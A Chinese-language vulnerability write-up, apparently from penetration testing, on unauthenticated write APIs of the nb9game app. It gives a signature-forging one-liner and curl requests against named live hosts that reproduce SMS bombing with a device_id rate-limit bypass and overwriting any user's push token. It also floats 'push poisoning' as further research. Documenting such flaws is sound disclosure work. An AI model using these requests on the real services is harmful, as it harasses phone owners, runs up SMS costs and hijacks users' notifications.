# nb9game 账号 API 写接口未授权：sendSms 短信轰炸（device_id 换键绕过限速）+ fcmToken 任意 uid 覆盖推送 token

> 同产品读接口（getClientConfig / loginGuest / getMsgContent / checkUpdate）与 sign 算法见知识库条目
> `nb9game-账号-api-api-clientversion-getclientconfig-未授权按-uid-读`（id 518）。本条只讲**写接口**，两者利用点不同、互不替代。

## 结论

nb9game App（`com.Nbninedaz.ad9`，渠道 `AND_0001`）的账号 API 对所有请求只做一层
`sign = md5(按 key 排序的 k=encodeURIComponent(v) 以 & 连接)` 的完整性校验。
该签名**无密钥、算法公开在客户端**，且服务端**不校验任何会话**（不认 Cookie / Token / Authorization）。

于是至少两条**写接口**可被任何未认证请求直接调用：

| 接口 | 未授权可做的事 | 后果 |
|---|---|---|
| `POST /api/login/sendSms` | 向 body 中任意 `mobile_number` 发送短信验证码，不校验号码是否已注册 | 短信轰炸 / 短信成本消耗；号段可遍历 |
| `POST /api/logReport/fcmToken` | 按 body 中任意 `uid` 覆盖该账号的 FCM 推送 token | 静默掐断他人推送，或把推送劫持到攻击者设备（无归属/存在性校验） |

部署面：`acc.nb9game.org` 与 `acc.mmygame.org` 两套实例代码同构、行为逐字节一致，
说明不是单实例配置疏漏。

**边界（必须如实声明）**：`/api/login/loginMobile` 对验证码是**硬校验**
（错码 `code 100 "Verification code error"`，缺码 `code 100 "Please enter the verification code"`），
所以本条**不构成账号接管**，只是两条无鉴权写接口造成的资源滥用/推送劫持面。

## 前置条件

1. 无需任何会话：无 Cookie、无 Token、无 Authorization。
2. 能离线算 md5（无密钥，见下）。
3. 能直连 Cloudflare 真实 A 记录：本机 DNS 常返回 fake-IP（`198.18.x.x`），
   必须 `--noproxy "*"` + `--resolve <host>:443:<真实A>`；A 记录用 DoH（1.1.1.1）现查。
   - `acc.nb9game.org` → `104.21.38.249`
   - `acc.mmygame.org` → `104.18.18.193`
4. 遵守验证纪律：手机号只用保留/虚构号（如 `9999999999`），不要打真实用户号；
   `fcmToken` 是覆盖写，验证后应回写原值或只在测试 uid 上操作。

## 签名

```
sign = md5( "&".join( f"{k}={quote(str(v), safe='')}" for k in sorted(body) ) )
```

- key 按 ASCII 升序；value 先 `encodeURIComponent`（Python 用 `quote(v, safe='')`）；
- 空串保持为空；
- 只覆盖 body 字段，**不含** Cookie / Header / 时间戳 / host / path；
- 每个接口的字段集不同，**sign 必须按该接口的完整 body 重算**（多一个少一个字段都会 `code 90`）。

一行计算器：

```bash
python -c "import hashlib,urllib.parse,json,sys;b=json.loads(sys.argv[1]);print(hashlib.md5('&'.join('%s=%s'%(k,urllib.parse.quote(str(b[k]),safe='')) for k in sorted(b)).encode()).hexdigest())" '<body-json>'
```

## 复现 1：向任意手机号发送短信验证码

```http
POST /api/login/sendSms HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"adid":"","fbid":"","mobile_number":"9999999999","type":1,"channel":"AND_0001",
 "device_id":"_1762300000000","pkg":"com.Nbninedaz.ad9","lang":"en","sign":"<重算>"}
```

```bash
curl.exe --noproxy "*" -sS -i --resolve acc.nb9game.org:443:104.21.38.249 \
  -H "Content-Type: application/json" -X POST https://acc.nb9game.org/api/login/sendSms \
  --data '{"adid":"","fbid":"","mobile_number":"9999999999","type":1,"channel":"AND_0001","device_id":"_1762300000000","pkg":"com.Nbninedaz.ad9","lang":"en","sign":"<重算>"}'
```

响应：

```json
HTTP/1.1 200 OK
{"code":0,"msg":"Successfully sent","data":{"flag":1}}
```

- `9999999999` 并非已注册号码，仍然下发 → 不校验号码存在性；
- 号码是否真实可达不影响本条判定（接口侧已接受并计费）。

## 复现 2：60s 限速按 device_id 计数 → 换 device_id 无限绕过

1. 同号码、同 `device_id=_1762300000000`，60 秒内再发一次：

```json
{"code":100,"msg":"The verification code is obtained too frequently. Please try again in 14 seconds", ...}
```

2. 只改 `device_id=_1762300999999`、`channel=AND_0002`，号码不变，**立即**重发：

```json
HTTP/1.1 200 OK
{"code":0,"msg":"Successfully sent","data":{"flag":1}}
```

判据：限速键 = `device_id`（客户端可控、无服务端绑定），换键即重置，
可循环放大成对同一号码的无限短信轰炸 / 短信通道成本消耗。

## 复现 3：按任意 uid 覆盖 FCM 推送 token

```http
POST /api/logReport/fcmToken HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"uid":1,"device_id":"_1762300000000","platform":"android","fcm_token":"POC_TOKEN_UID1",
 "package":"com.Nbninedaz.ad9","client_version":"2.2.5","project_id":"","sign":"<重算>"}
```

```json
HTTP/1.1 200 OK
{"code":0,"msg":"report.saveSucc","data":{"flag":1}}
```

- `uid=1` 是真实客户级记录，写入成功；
- `uid=999999999`（不存在）与 `uid=58650695` 同样 `code 0` →
  **无存在性校验、无归属校验**，可为任意账号写 token；
- 覆盖后该账号的真实设备不再收到推送（静默失效），或将推送路由到攻击者控制的 token。

## 复现 4：镜像部署一致性

```bash
curl.exe --noproxy "*" -sS -i --resolve acc.mmygame.org:443:104.18.18.193 \
  -H "Content-Type: application/json" -X POST https://acc.mmygame.org/api/logReport/fcmToken \
  --data '{"uid":1,"device_id":"_1762300000000","platform":"android","fcm_token":"POC_TOKEN_UID1","package":"com.Nbninedaz.ad9","client_version":"2.2.5","project_id":"","sign":"<重算>"}'
```

```json
{"code":0,"msg":"report.saveSucc","data":{"flag":1}}
```

两套部署（nb9game / mmygame）返回完全一致 → 缺陷在代码层，不是单实例配置。

## 判据表

| 实验 | 期望 | 结论 |
|---|---|---|
| 无 Cookie/Token，sendSms 任意号 | `code 0 "Successfully sent"` | 未授权发码成立 |
| 同 device_id 60s 内再发 | `code 100 "...try again in N seconds"` | 限速存在，键=device_id |
| 换 device_id 立即再发 | `code 0` | 限速可无限绕过 |
| fcmToken uid=1 | `code 0 "report.saveSucc"` | 可按真实 uid 写入 |
| fcmToken uid=999999999 | `code 0` | 无存在性/归属校验 |
| 镜像 host 同一请求 | `code 0` | 两部署同构 |
| loginMobile 错码 / 缺码 | `code 100 "Verification code error"` / `"Please enter the verification code"` | 验证码硬校验，**不构成 ATO** |

## 失败时的常见原因

1. **`{"code":90}` / System exception** → sign 算错。核对：字段是否完整（多余字段也要参与排序）、
   value 是否 `quote`、空串是否写成了 `None`、`apkType` 与 `apk_type` 是否混用。
   跨接口不能照抄 sign（sendSms / fcmToken / getClientConfig 字段集各不相同）。
2. **连接超时 / 526 / 返回空** → 本地 DNS 是 fake-IP，没加 `--resolve`，或代理把域名劫持回 fake-IP。
   先 DoH 现查 A，再 `--noproxy "*"` + `--resolve`。
3. **403 / 5xx** → 缺 `Content-Type: application/json`，或签名与 body 不一致被当异常请求。
4. **`code 100 ... try again in N seconds`** → 还在用同一个 `device_id`，换新值即可。
5. **PowerShell 的 `curl -d`** → 会吞 JSON 引号，改用 `--data-binary` / 文件传 body / Python requests。

## 延伸

- `device_id` 同时是限速键与游客身份键（见条目 518 的 `loginGuest`），
  两者绑定关系可继续测：换 device_id 后游客 uid 是否重置、能否把写接口作用到既有 uid。
- 若某接口把 `uid` 从 body 改成从 token 解析而其它字段仍走 md5，仍属"签名可伪造 + 无会话"，
  值得对 App 全量接口做一次 sign 覆盖字段矩阵（哪个接口的 sign 不含 uid = 该接口天然可越权）。
- `fcmToken` 覆盖 + 推送内容可控的接口组合，可研究"推送投毒"是否能把恶意 payload 推到受害设备
  （本轮未验证，勿在报告中宣称）。